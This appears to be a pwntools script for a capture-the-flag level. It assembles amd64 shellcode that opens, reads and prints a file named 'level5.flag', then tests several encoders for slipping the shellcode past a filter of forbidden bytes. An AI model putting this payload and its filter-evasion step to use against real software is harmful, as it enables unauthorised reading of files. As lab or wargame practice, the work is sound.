#!/usr/bin/env python3
from pwn import *

context.arch = "amd64"
bad = bytes(sorted(set(bytes.fromhex("0a0d2fff0f05")) | set(range(0x40, 0x66)) | {0x68}))

stage2 = asm(
    """
    xor eax, eax
    push rax
    mov rbx, 0x00000067616c662e
    push rbx
    mov rbx, 0x356c6576656c
    push rbx
    mov rdi, rsp
    xor esi, esi
    cdq
    push 2
    pop rax
    syscall
    mov rdi, rax
    mov rsi, rsp
    xor edx, edx
    mov dh, 4
    xor eax, eax
    syscall
    mov rdx, rax
    push 1
    pop rdi
    xor eax, eax
    mov al, 1
    syscall
    """
)
print("stage2", len(stage2))
for expr in [
    "encoders.encode(stage2, avoid=bad)",
    "encoders.amd64.delta.encode(stage2, avoid=bad)",
    "encoders.amd64.xor.encode(stage2, avoid=bad)",
]:
    try:
        blob = eval(expr)
        print(expr, "len", len(blob), "hits", sorted(set(blob) & set(bad)))
    except Exception as e:
        print(expr, "ERR", type(e).__name__, e)
